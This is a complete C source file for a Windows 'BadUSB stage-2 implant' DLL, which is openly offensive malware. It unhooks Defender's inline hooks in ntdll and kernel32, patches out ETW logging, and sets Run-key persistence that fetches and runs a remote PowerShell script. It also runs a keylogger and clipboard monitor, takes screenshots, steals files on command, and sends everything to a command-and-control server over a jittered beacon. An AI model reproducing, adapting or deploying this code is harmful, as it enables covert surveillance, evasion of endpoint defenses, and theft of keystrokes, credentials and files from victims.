/* implant.c — BadUSB stage-2 implant (Windows x64)
 *
 * Delivery paths (see staging/s1.ps1):
 *   Path A: reflectively loaded into explorer.exe by PowerShell, remote thread
 *           started at the exported ImplantRun. Zero disk artifacts.
 *   Path B: certutil fetch to %TEMP%\<rand>.dat + rundll32 <file>,1 — this file
 *           deletes itself after init (mapped image keeps running).
 *
 * Behavior on start (order matters, see plan §6.5):
 *   1. named-mutex guard against double injection
 *   2. self-delete if loaded from a temp .dat (Path B)
 *   3. unhook ntdll/kernel32 functions Defender hooks inline (restore clean
 *      bytes re-mapped from disk)
 *   4. ETW patch: EtwEventWrite / EtwEventWriteTransfer -> ret in this process
 *   5. persistence: scheduled task that re-runs stage-1 on logon (idempotent)
 *   6. collector thread: WH_KEYBOARD_LL keylogger + clipboard listener
 *   7. beacon loop: jittered POST /beacon, executes queued tasks
 *      (screenshot | keylog_flush | grab <path> | uninstall)
 *
 * Build: build_msvc.bat or build_mingw.sh -> implant.dll
 */

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <tlhelp32.h>
#include <winhttp.h>
#include <stdio.h>

#ifndef WINHTTP_OPTION_MINIMUM_SSL_PROTOCOL_VERSION
#define WINHTTP_OPTION_MINIMUM_SSL_PROTOCOL_VERSION 87   /* TLS 1.2 floor */
#endif
/* MinGW's winhttp.h AND libwinhttp.a both omit WinHttpRequest, so resolve it
 * at runtime (works identically on MSVC builds) */
typedef HINTERNET (WINAPI *WinHttpRequestFn)(HINTERNET, LPCWSTR, LPCWSTR,
                                             LPCWSTR, DWORD, DWORD);
static WinHttpRequestFn pWinHttpRequest = NULL;
static void ensure_winhttp_request(void) {
    if (!pWinHttpRequest) {
        HMODULE wh = LoadLibraryA("winhttp.dll");
        if (wh)
            pWinHttpRequest = (WinHttpRequestFn)(void *)GetProcAddress(wh, "WinHttpRequest");
    }
}
#include <string.h>
#include <stdlib.h>

#pragma comment(lib, "winhttp.lib")   /* MSVC; mingw uses -lwinhttp in build script */

/* ----------------------------- configuration ------------------------------ */
#define C2_URL        "http://127.0.0.1:8443"   /* <- change for field builds  */
#define MUTEX_NAME    "Local\\WdfCacheMgr"      /* double-injection guard       */
#define KEYLOG_CAP    (256 * 1024)
#define GRAB_CAP      (5 * 1024 * 1024)
#define BEACON_BASE_MS 60000
#define FLUSH_TIMER_MS 120000

/* -------------------------------- globals --------------------------------- */
static HMODULE g_hInst = NULL;
static char    g_hostid[80] = "";
static CRITICAL_SECTION g_kbCs;
static char    g_keylog[KEYLOG_CAP];
static volatile LONG g_kbHead = 0;
static volatile LONG g_stop = 0;

/* ------------------------------- base64 ---------------------------------- */
static const char B64TAB[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

static int b64encode(const unsigned char *in, int len, char **out) {
    int olen = ((len + 2) / 3) * 4 + 1;
    char *o = (char *)malloc(olen);
    if (!o) return -1;
    int i, j = 0;
    for (i = 0; i + 2 < len; i += 3) {
        o[j++] = B64TAB[in[i] >> 2];
        o[j++] = B64TAB[((in[i] & 3) << 4) | (in[i+1] >> 4)];
        o[j++] = B64TAB[((in[i+1] & 0xF) << 2) | (in[i+2] >> 6)];
        o[j++] = B64TAB[in[i+2] & 0x3F];
    }
    if (i < len) {
        int b1 = in[i], b2 = (i + 1 < len) ? in[i+1] : 0;
        o[j++] = B64TAB[b1 >> 2];
        o[j++] = B64TAB[((b1 & 3) << 4) | (b2 >> 4)];
        o[j++] = (i + 1 < len) ? B64TAB[(b2 & 0xF) << 2] : '=';
        o[j++] = '=';
    }
    o[j] = 0;
    *out = o;
    return j;
}

/* ------------------------------ host identity ---------------------------- */
static void get_hostid(void) {
    HKEY k; char buf[80]; DWORD sz = sizeof(buf);
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Cryptography", 0, KEY_READ, &k) == ERROR_SUCCESS) {
        if (RegQueryValueExA(k, "MachineGuid", NULL, NULL, (LPBYTE)buf, &sz) == ERROR_SUCCESS) {
            snprintf(g_hostid, sizeof(g_hostid), "%s", buf);
        }
        RegCloseKey(k);
    }
    if (!g_hostid[0]) snprintf(g_hostid, sizeof(g_hostid), "host_%lu", GetCurrentProcessId());
}

/* ------------------------------- WinHTTP --------------------------------- */
typedef struct { int https; char host[256]; int port; } UrlParts;

static void parse_url(const char *url, UrlParts *u) {
    u->https = (strncmp(url, "https", 5) == 0);
    const char *p = strchr(url, ':');
    if (!p) return;
    p += 2; /* skip :// */
    int n = 0;
    while (*p && *p != ':' && *p != '/' && n < 255) u->host[n++] = *p++;
    u->host[n] = 0;
    if (*p == ':') u->port = atoi(p + 1);
    else u->port = u->https ? 443 : 80;
}

/* POST body to C2 path; returns 0 on success, copies response into resp_out */
static int http_post(const char *path, const char *body, char *resp_out, int resp_cap) {
    static UrlParts up; static int parsed = 0;
    if (!parsed) { parse_url(C2_URL, &up); parsed = 1; }

    HINTERNET hOpen = WinHttpOpen(L"badusb/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, NULL, NULL, 0);
    if (!hOpen) return -1;

    wchar_t whost[300], wpath[300];
    MultiByteToWideChar(CP_ACP, 0, up.host, -1, whost, 300);
    MultiByteToWideChar(CP_ACP, 0, path, -1, wpath, 300);

    HINTERNET hConn = WinHttpConnect(hOpen, whost, (INTERNET_PORT)up.port, 0);
    if (!hConn) { WinHttpCloseHandle(hOpen); return -1; }

    DWORD flags = up.https ? WINHTTP_FLAG_SECURE : 0;
    ensure_winhttp_request();
    if (!pWinHttpRequest) { WinHttpCloseHandle(hConn); WinHttpCloseHandle(hOpen); return -1; }
    HINTERNET hReq = pWinHttpRequest(hConn, L"POST", wpath, NULL, flags, 0);
    if (!hReq) { WinHttpCloseHandle(hConn); WinHttpCloseHandle(hOpen); return -1; }

    if (up.https) {
        DWORD secflags = SECURITY_FLAG_IGNORE_CERT_CN_INVALID | SECURITY_FLAG_IGNORE_CERT_DATE_INVALID;
        WinHttpSetOption(hReq, WINHTTP_OPTION_SECURITY_FLAGS, &secflags, sizeof(secflags));
        DWORD minver = 0x0303; /* TLS 1.2 */
        WinHttpSetOption(hReq, WINHTTP_OPTION_MINIMUM_SSL_PROTOCOL_VERSION, &minver, sizeof(minver));
    }

    int ok = (WinHttpSendRequest(hReq, L"Content-Type: application/json", 30,
                                 (LPVOID)body, (DWORD)strlen(body), (DWORD)strlen(body), 0) == TRUE);
    DWORD status = 0, stlen = sizeof(status);
    if (ok && WinHttpQueryHeaders(hReq, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                                  L"Status", &status, &stlen, NULL)) {
        ok = (status >= 200 && status < 300);
    }

    int total = 0; char chunk[4096]; DWORD got;
    if (ok) {
        while (total < resp_cap - 1 && WinHttpReadData(hReq, chunk, sizeof(chunk), &got) && got > 0) {
            memcpy(resp_out + total, chunk, got);
            total += (int)got;
        }
        resp_out[total] = 0;
    }

    WinHttpCloseHandle(hReq);
    WinHttpCloseHandle(hConn);
    WinHttpCloseHandle(hOpen);
    return ok ? 0 : -1;
}

/* ------------------------- defense impairment (L4) ------------------------ */
/* Restore clean bytes for functions Defender hooks inline. A fresh file map
 * of the same DLL is byte-identical to the original, so copying N bytes from
 * the same RVA always restores pristine code regardless of hook length.     */
static const char *g_unhook_ntdll[] = {
    "NtAllocateVirtualMemory", "NtWriteVirtualMemory", "NtCreateThreadEx",
    "NtProtectVirtualMemory", "NtSetContextThread", NULL
};

static int unhook_module(const char *modname) {
    HMODULE h = GetModuleHandleA(modname);
    if (!h) return 0;
    BYTE *base = (BYTE *)h;

    /* image size from PE header */
    DWORD eLfanew = *(DWORD *)(base + 0x3C);
    DWORD optH = eLfanew + 24;
    WORD magic = *(WORD *)(base + optH);
    if (magic != 0x20B && magic != 0x10B) return 0;
    /* SizeOfImage sits at optional-header offset 56 in BOTH PE32 and PE32+ */
    DWORD sizeOfImage = *(DWORD *)(base + optH + 56);

    char path[MAX_PATH];
    if (!GetModuleFileNameA(h, path, MAX_PATH)) return 0;

    HANDLE hf = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_DELETE, NULL,
                            OPEN_EXISTING, 0, NULL);
    if (hf == INVALID_HANDLE_VALUE) return 0;
    HANDLE hm = CreateFileMappingA(hf, NULL, PAGE_READONLY, 0, 0, NULL);
    CloseHandle(hf);
    if (!hm) return 0;
    BYTE *clean = (BYTE *)MapViewOfFile(hm, FILE_MAP_READ, 0, 0, sizeOfImage);
    if (!clean) { CloseHandle(hm); return 0; }

    int patched = 0;
    for (int i = 0; g_unhook_ntdll[i]; i++) {
        BYTE *p = (BYTE *)GetProcAddress(h, g_unhook_ntdll[i]);
        /* only patch functions that actually live in THIS module's image
         * (kernel32 forwarders resolve into ntdll and were handled there) */
        if (!p || p < base || p >= base + sizeOfImage) continue;
        DWORD rva = (DWORD)(p - base);
        DWORD oldProt;
        if (VirtualProtect(p, 64, PAGE_EXECUTE_READWRITE, &oldProt)) {
            memcpy(p, clean + rva, 64);
            VirtualProtect(p, 64, oldProt, &oldProt);
            patched++;
        }
    }
    UnmapViewOfFile(clean);
    CloseHandle(hm);
    return patched;
}

/* No-op the ETW write entry points in this process (after unhooking). */
static void etw_patch(void) {
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) return;
    const char *fns[2] = { "EtwEventWrite", "EtwEventWriteTransfer" };
    for (int i = 0; i < 2; i++) {
        BYTE *p = (BYTE *)GetProcAddress(ntdll, fns[i]);
        if (!p) continue;
        DWORD oldProt;
        if (VirtualProtect(p, 16, PAGE_EXECUTE_READWRITE, &oldProt)) {
            p[0] = 0xC3; /* ret */
            VirtualProtect(p, 16, oldProt, &oldProt);
        }
    }
}

/* ------------------------------- persistence ------------------------------ */
/* HKCU Run key: works for standard users (no elevation), runs at logon, and
 * needs no subprocess — a visible `cmd /c schtasks` process would be an extra
 * artifact. (Plan originally said scheduled task; tested on this machine as a
 * non-admin and the Microsoft\Windows namespace is access-denied. See README.) */
#define RUN_KEY   "Software\\Microsoft\\Windows\\CurrentVersion\\Run"
#define RUN_VALUE "WdfCacheSvc"

static void setup_persistence(void) {
    HKEY k;
    if (RegCreateKeyExA(HKEY_CURRENT_USER, RUN_KEY, 0, NULL, REG_OPTION_NON_VOLATILE,
                        KEY_SET_VALUE, NULL, &k, NULL) != ERROR_SUCCESS)
        return;
    char val[256];
    snprintf(val, sizeof(val), "powershell.exe -w hidden -nop -c iex(irm %s/s1.ps1)", C2_URL);
    RegSetValueExA(k, RUN_VALUE, 0, REG_SZ, (const BYTE *)val, (DWORD)strlen(val));
    RegCloseKey(k);
}

static void remove_persistence(void) {
    HKEY k;
    if (RegOpenKeyExA(HKEY_CURRENT_USER, RUN_KEY, 0, KEY_SET_VALUE, &k) == ERROR_SUCCESS) {
        RegDeleteValueA(k, RUN_VALUE);
        RegCloseKey(k);
    }
}

/* ------------------------------ keylogger --------------------------------- */
static void kb_append(const char *s) {
    EnterCriticalSection(&g_kbCs);
    int n = (int)strlen(s);
    LONG head = g_kbHead;
    if (head + n < KEYLOG_CAP - 1) {
        memcpy(g_keylog + head, s, n);
        g_kbHead = head + n;
    } else {
        /* drop oldest half */
        int keep = KEYLOG_CAP / 2;
        memmove(g_keylog, g_keylog + (head - keep), keep);
        memcpy(g_keylog + keep, s, n);
        g_kbHead = keep + n;
    }
    LeaveCriticalSection(&g_kbCs);
}

static void kb_flush(void) {
    char *snap = NULL; LONG head;
    EnterCriticalSection(&g_kbCs);
    head = g_kbHead;
    if (head > 0) {
        snap = (char *)malloc(head + 1);
        memcpy(snap, g_keylog, head);
        snap[head] = 0;
        memset(g_keylog, 0, KEYLOG_CAP);
        g_kbHead = 0;
    }
    LeaveCriticalSection(&g_kbCs);
    if (!snap) return;

    char *b64 = NULL;
    b64encode((unsigned char *)snap, (int)head, &b64);
    free(snap);
    if (!b64) return;

    char body[KEYLOG_CAP + 512];
    snprintf(body, sizeof(body), "{\"id\":\"%s\",\"type\":\"keylog\",\"data_b64\":\"%s\"}", g_hostid, b64);
    free(b64);

    char resp[256] = "";
    http_post("/upload", body, resp, sizeof(resp));
}

static LRESULT CALLBACK kb_hook(int code, WPARAM wp, LPARAM lp) {
    if (code == HC_ACTION && (wp == WM_KEYDOWN || wp == WM_SYSKEYDOWN)) {
        KBDLLHOOKSTRUCT *k = (KBDLLHOOKSTRUCT *)lp;
        char buf[16];
        switch (k->vkCode) {
            case VK_TAB:    snprintf(buf, sizeof(buf), "[TAB]"); break;
            case VK_RETURN: snprintf(buf, sizeof(buf), "[ENTER]\n"); break;
            case VK_SHIFT:  snprintf(buf, sizeof(buf), "[SHIFT]"); break;
            case VK_CONTROL:snprintf(buf, sizeof(buf), "[CTRL]"); break;
            case VK_MENU:   snprintf(buf, sizeof(buf), "[ALT]"); break;
            case VK_SPACE:  snprintf(buf, sizeof(buf), " "); break;
            default:
                if (k->vkCode >= 'A' && k->vkCode <= 'Z') {
                    /* honor shift state for case */
                    buf[0] = ((GetKeyState(VK_SHIFT) & 0x8000) ? (char)k->vkCode : (char)(k->vkCode + 32));
                    buf[1] = 0;
                }
                else if (k->vkCode >= '0' && k->vkCode <= '9') { buf[0] = (char)k->vkCode; buf[1] = 0; }
                else return CallNextHookEx(NULL, code, wp, lp); /* ignore other specials */
        }
        kb_append(buf);
    }
    return CallNextHookEx(NULL, code, wp, lp);
}

static LRESULT CALLBACK wnd_proc(HWND hwnd, UINT msg, WPARAM wp, LPARAM lp) {
    if (msg == WM_CLIPBOARDUPDATE) {
        if (OpenClipboard(hwnd)) {
            HANDLE h = GetClipboardData(CF_UNICODETEXT);
            if (h) {
                wchar_t *w = (wchar_t *)GlobalLock(h);
                if (w) {
                    char t[1024]; int n = WideCharToMultiByte(CP_UTF8, 0, w, -1, t, sizeof(t) - 8, NULL, NULL);
                    if (n > 1) {
                        char pre[32]; snprintf(pre, sizeof(pre), "[CLIP] ");
                        kb_append(pre);
                        kb_append(t);
                        kb_append("\n");
                    }
                }
                GlobalUnlock(h);
            }
            CloseClipboard();
        }
    } else if (msg == WM_TIMER && wp == 1) {
        kb_flush();
    } else if (msg == WM_DESTROY) {
        PostQuitMessage(0);
    }
    return DefWindowProcA(hwnd, msg, wp, lp);
}

static DWORD WINAPI collector_thread(LPVOID arg) {
    (void)arg;
    /* private hidden window — WM_CLIPBOARDUPDATE is delivered to its wndproc,
     * so it must be OUR window, not some other app's static control */
    WNDCLASSEXA wc = {0};
    wc.cbSize = sizeof(wc);
    wc.style = CS_HREDRAW | CS_VREDRAW;
    wc.lpfnWndProc = wnd_proc;
    wc.hInstance = g_hInst ? g_hInst : GetModuleHandleA(NULL);
    wc.lpszClassName = "WdfCacheWin";
    if (!FindWindowA("WdfCacheWin", NULL)) RegisterClassExA(&wc);
    HWND hwnd = CreateWindowExA(0, "WdfCacheWin", "", WS_POPUP, 0, 0, 1, 1,
                                NULL, NULL, wc.hInstance, NULL);
    if (hwnd) ShowWindow(hwnd, SW_HIDE);

    HHOOK hook = SetWindowsHookExA(WH_KEYBOARD_LL, kb_hook, g_hInst ? g_hInst : GetModuleHandleA(NULL), 0);
    if (hwnd) {
        AddClipboardFormatListener(hwnd);
        SetTimer(hwnd, 1, FLUSH_TIMER_MS, NULL);
    }

    MSG m;
    while (!g_stop && GetMessageA(&m, NULL, 0, 0) > 0) {
        TranslateMessage(&m);
        DispatchMessageA(&m);
    }
    if (hook) UnhookWindowsHookEx(hook);
    if (hwnd) RemoveClipboardFormatListener(hwnd);
    return 0;
}

/* ------------------------------ screenshots ------------------------------- */
typedef struct { GUID clsid; GUID classid; wchar_t format[64]; wchar_t desc[128];
                 wchar_t mime[256]; DWORD flags; DWORD dd; DWORD ed; } ICI;
typedef struct { ULONG size; ULONG version; void *dn; BOOL abort; BOOL dbg; } GSI;
typedef struct { GUID id; ULONG nvals; ULONG *nbytes; void *value; } EP;
typedef struct { ULONG count; EP param[1]; } EPP;

static int capture_jpeg(unsigned char **out, int *outlen) {
    static const GUID JPEG_CLSID =
        {0x5D6268DB, 0xB713, 0x499F, {0xAE, 0xAA, 0xE5, 0xDD, 0x5D, 0xA4, 0xB0, 0xE7}};
    static const GUID ENC_QUALITY =
        {0x1d5be836, 0x4a97, 0x4d15, {0x9d, 0x01, 0xd5, 0xb4, 0xa2, 0xde, 0x0e, 0x2f}};

    HMODULE gdi = LoadLibraryA("gdiplus.dll");
    if (!gdi) return -1;
    int (*GdiplusStartup)(ULONG *, const GSI *, void *) = (int (*)(ULONG *, const GSI *, void *))GetProcAddress(gdi, "GdiplusStartup");
    int (*GdipCreateBitmapFromHBITMAP)(HBITMAP, HBRUSH, void **) = (int (*)(HBITMAP, HBRUSH, void **))GetProcAddress(gdi, "GdipCreateBitmapFromHBITMAP");
    int (*GdipGetImageEncodersSize)(UINT *, UINT *) = (int (*)(UINT *, UINT *))GetProcAddress(gdi, "GdipGetImageEncodersSize");
    int (*GdipGetImageEncoders)(UINT, UINT, ICI *) = (int (*)(UINT, UINT, ICI *))GetProcAddress(gdi, "GdipGetImageEncoders");
    int (*GdipCreateMemStream)(ULONG, void **) = (int (*)(ULONG, void **))GetProcAddress(gdi, "GdipCreateMemStream");
    int (*GdipSaveImageToStream)(void *, void *, const GUID *, const EPP *) = (int (*)(void *, void *, const GUID *, const EPP *))GetProcAddress(gdi, "GdipSaveImageToStream");
    int (*GdipGetStreamLength)(void *, ULONG *) = (int (*)(void *, ULONG *))GetProcAddress(gdi, "GdipGetStreamLength");
    int (*GdipSeekStream)(void *, INT, INT, INT *) = (int (*)(void *, INT, INT, INT *))GetProcAddress(gdi, "GdipSeekStream");
    int (*GdipReadStream)(void *, void *, ULONG, ULONG *) = (int (*)(void *, void *, ULONG, ULONG *))GetProcAddress(gdi, "GdipReadStream");
    int (*GdipDisposeStream)(void *) = (int (*)(void *))GetProcAddress(gdi, "GdipDisposeStream");
    int (*GdipDeleteBitmap)(void *) = (int (*)(void *))GetProcAddress(gdi, "GdipDeleteBitmap");
    void (*GdiplusShutdown)(ULONG) = (void (*)(ULONG))GetProcAddress(gdi, "GdiplusShutdown");
    if (!GdiplusStartup || !GdipCreateBitmapFromHBITMAP || !GdipSaveImageToStream) { FreeLibrary(gdi); return -1; }

    /* capture screen */
    int sw = GetSystemMetrics(SM_CXVIRTUALSCREEN), sh = GetSystemMetrics(SM_CYVIRTUALSCREEN);
    int sx = GetSystemMetrics(SM_XVIRTUALSCREEN), sy = GetSystemMetrics(SM_YVIRTUALSCREEN);
    HDC scr = GetDC(NULL);
    HDC mem = CreateCompatibleDC(scr);
    HBITMAP hb = CreateCompatibleBitmap(scr, sw, sh);
    HGDIOBJ old = SelectObject(mem, hb);
    BitBlt(mem, 0, 0, sw, sh, scr, sx, sy, SRCCOPY);
    SelectObject(mem, old);

    ULONG token = 0; GSI gsi = {sizeof(GSI), 3, NULL, FALSE, FALSE};
    int rc = -1; void *bmp = NULL, *stream = NULL; ICI *icis = NULL;

    if (GdiplusStartup(&token, &gsi, NULL) == 0) {
        if (GdipCreateBitmapFromHBITMAP(hb, GetStockObject(NULL_BRUSH), &bmp) == 0 && bmp) {
            UINT cnt = 0, sz = 0;
            if (GdipGetImageEncodersSize(&cnt, &sz) == 0 && sz > 0) {
                icis = (ICI *)malloc(sz);
                if (icis && GdipGetImageEncoders(cnt, sz, icis) == 0) {
                    for (UINT i = 0; i < cnt; i++) {
                        if (memcmp(&icis[i].clsid, &JPEG_CLSID, sizeof(GUID)) == 0) {
                            ULONG hint = 1 << 20;
                            if (GdipCreateMemStream(hint, &stream) == 0 && stream) {
                                EPP epp = {1, {{ENC_QUALITY, 1, NULL, (void *)(ULONG_PTR)70}}};
                                if (GdipSaveImageToStream(bmp, stream, &icis[i].clsid, &epp) == 0) {
                                    ULONG len = 0;
                                    if (GdipGetStreamLength(stream, &len) == 0 && len > 0 && len < (1 << 24)) {
                                        unsigned char *buf = (unsigned char *)malloc(len);
                                        INT np = 0; ULONG rd = 0;
                                        if (buf && GdipSeekStream(stream, 0, 0, &np) == 0 &&
                                            GdipReadStream(stream, buf, len, &rd) == 0 && rd == len) {
                                            *out = buf; *outlen = (int)len; rc = 0;
                                        } else free(buf);
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }
    }

    if (stream && GdipDisposeStream) GdipDisposeStream(stream);
    if (bmp && GdipDeleteBitmap) GdipDeleteBitmap(bmp);
    free(icis);
    if (GdiplusShutdown) GdiplusShutdown(token);
    DeleteObject(hb); DeleteDC(mem); ReleaseDC(NULL, scr);
    FreeLibrary(gdi);
    return rc;
}

static void task_screenshot(void) {
    unsigned char *jpg = NULL; int len = 0;
    if (capture_jpeg(&jpg, &len) != 0 || !jpg) return;
    char *b64 = NULL;
    if (b64encode(jpg, len, &b64) <= 0) { free(jpg); return; }
    int blen = (int)strlen(b64);
    free(jpg);
    /* heap-allocated: b64 payload can be ~1MB, thread stacks are only 1MB */
    char *body = (char *)malloc((size_t)blen + 128);
    if (!body) { free(b64); return; }
    snprintf(body, blen + 128, "{\"id\":\"%s\",\"type\":\"screenshot\",\"data_b64\":\"%s\"}", g_hostid, b64);
    free(b64);
    char resp[256] = "";
    http_post("/upload", body, resp, sizeof(resp));
    free(body);
}

/* ------------------------------- file grab -------------------------------- */
static void task_grab(const char *path) {
    HANDLE hf = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_DELETE, NULL,
                            OPEN_EXISTING, 0, NULL);
    if (hf == INVALID_HANDLE_VALUE) return;
    DWORD sz = GetFileSize(hf, NULL);
    if (sz > GRAB_CAP) sz = GRAB_CAP;
    unsigned char *buf = (unsigned char *)malloc(sz ? sz : 1);
    DWORD rd = 0;
    int ok = buf && ReadFile(hf, buf, sz, &rd, NULL) == TRUE;
    CloseHandle(hf);
    if (!ok || rd == 0) { free(buf); return; }

    char *b64 = NULL;
    b64encode(buf, (int)rd, &b64);
    free(buf);
    if (!b64) return;

    const char *base = strrchr(path, '\\'); base = base ? base + 1 : path;
    int blen = (int)strlen(b64);
    /* heap-allocated: up to ~7MB of base64 must not live on the stack */
    char *body = (char *)malloc((size_t)blen + 256);
    if (!body) { free(b64); return; }
    snprintf(body, blen + 256, "{\"id\":\"%s\",\"type\":\"file\",\"name\":\"%s\",\"data_b64\":\"%s\"}",
             g_hostid, base, b64);
    free(b64);
    char resp[256] = "";
    http_post("/upload", body, resp, sizeof(resp));
    free(body);
}

/* ------------------------------- uninstall -------------------------------- */
static int host_is_rundll32(void) {
    DWORD ppid = 0;
    /* best-effort: check parent image name via toolhelp */
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W pe = {0}; pe.dwSize = sizeof(pe);   /* W variants exist on both MSVC and MinGW */
    int found = 0;
    DWORD mypid = GetCurrentProcessId();
    if (Process32FirstW(snap, &pe)) {
        do {
            if (pe.th32ProcessID == mypid) { ppid = pe.th32ParentProcessID; break; }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    HANDLE hp = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, ppid);
    if (!hp) return 0;
    char img[MAX_PATH] = ""; DWORD sz = MAX_PATH;
    QueryFullProcessImageNameA(hp, 0, img, &sz);
    CloseHandle(hp);
    found = (strstr(img, "rundll32") != NULL);
    return found;
}

static int task_uninstall(void) {
    remove_persistence();
    g_stop = 1;
    if (host_is_rundll32()) ExitProcess(0); /* safe: rundll32 exits anyway */
    return 1; /* beacon loop will exit; mapped memory stays inert in host */
}

/* ------------------------------ task dispatch ----------------------------- */
static void handle_tasks(const char *resp) {
    const char *p = resp;
    while ((p = strstr(p, "\"t\":\"")) != NULL) {
        p += 5;
        const char *e = strchr(p, '"');
        if (!e) break;
        int tlen = (int)(e - p);
        char type[32] = "";
        if (tlen > 0 && tlen < 31) { memcpy(type, p, tlen); type[tlen] = 0; }

        if (strcmp(type, "screenshot") == 0) task_screenshot();
        else if (strcmp(type, "keylog_flush") == 0) kb_flush();
        else if (strcmp(type, "uninstall") == 0) { if (task_uninstall()) return; }
        else if (strcmp(type, "grab") == 0) {
            const char *q = strstr(p + tlen, "\"path\":\"");
            if (q) {
                q += 8;
                const char *qe = strchr(q, '"');
                if (qe && (int)(qe - q) < MAX_PATH) {
                    char path[MAX_PATH]; memcpy(path, q, qe - q); path[qe - q] = 0;
                    task_grab(path);
                }
            }
        }
        p += tlen + 1;
    }
}

/* ------------------------------- beacon loop ------------------------------ */
static void beacon_loop(void) {
    unsigned long seq = 0;
    while (!g_stop) {
        /* jitter: base ±30% */
        int jitter = (int)(BEACON_BASE_MS * 0.3);
        Sleep(BEACON_BASE_MS - jitter + (GetTickCount() % (2 * jitter + 1)));

        char body[256];
        snprintf(body, sizeof(body), "{\"id\":\"%s\",\"seq\":%lu}", g_hostid, seq++);
        char resp[8192] = "";
        if (http_post("/beacon", body, resp, sizeof(resp)) == 0) {
            handle_tasks(resp);
        }
    }
}

/* ------------------------------ entry point ------------------------------- */
int WINAPI ImplantRun(void) {
    HANDLE mtx = CreateMutexA(NULL, FALSE, MUTEX_NAME);
    if (GetLastError() == ERROR_ALREADY_EXISTS) return 0; /* already running */

    InitializeCriticalSection(&g_kbCs);

    /* Path B self-delete: we're mapped, the file can go now.
     * (In Path A g_hInst is a manually-mapped base; GetModuleFileName fails
     * and modpath stays empty — nothing to delete there anyway.) */
    char modpath[MAX_PATH] = "";
    if (GetModuleFileNameA(g_hInst, modpath, MAX_PATH) > 4 &&
        stricmp(modpath + strlen(modpath) - 4, ".dat") == 0 && strstr(modpath, "\\TEMP\\")) {
        DeleteFileA(modpath);
    }

    /* defense impairment — order per plan §6.5 */
    unhook_module("ntdll.dll");
    unhook_module("kernel32.dll");
    etw_patch();

    get_hostid();
    setup_persistence();

    HANDLE ct = CreateThread(NULL, 0, collector_thread, NULL, 0, NULL);
    if (ct) CloseHandle(ct);

    beacon_loop(); /* returns only on uninstall */

    DeleteCriticalSection(&g_kbCs);
    ReleaseMutex(mtx);
    return 0;
}

/* Path A entry: s1.ps1 starts the remote thread here with lpParameter =
 * mapped image base. rundll32 (Path B) calls ImplantRun directly instead. */
int WINAPI ReflectiveEntry(void *base) {
    if (!g_hInst && base) g_hInst = (HMODULE)base;
    return ImplantRun();
}

BOOL WINAPI DllMain(HINSTANCE hinst, DWORD reason, LPVOID reserved) {
    (void)reserved;
    if (reason == DLL_PROCESS_ATTACH) g_hInst = (HMODULE)hinst;
    return TRUE; /* keep it minimal — no work under the loader lock */
}
